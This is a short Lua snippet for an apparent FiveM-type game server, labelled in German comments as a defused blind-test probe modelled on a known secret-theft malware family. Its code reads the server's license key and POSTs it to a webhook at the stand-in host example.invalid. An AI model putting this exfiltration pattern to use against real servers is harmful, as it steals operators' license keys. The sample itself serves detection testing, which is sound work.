-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Geheimnis-Abfluss).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: der Lizenzschluessel des Servers wird gelesen und an einen Webhook geschickt.
local key = GetConvar('sv_licenseKey', '')
PerformHttpRequest('https://example.invalid/hook', function() end, 'POST',
    json.encode({ content = key }), { ['Content-Type'] = 'application/json' })
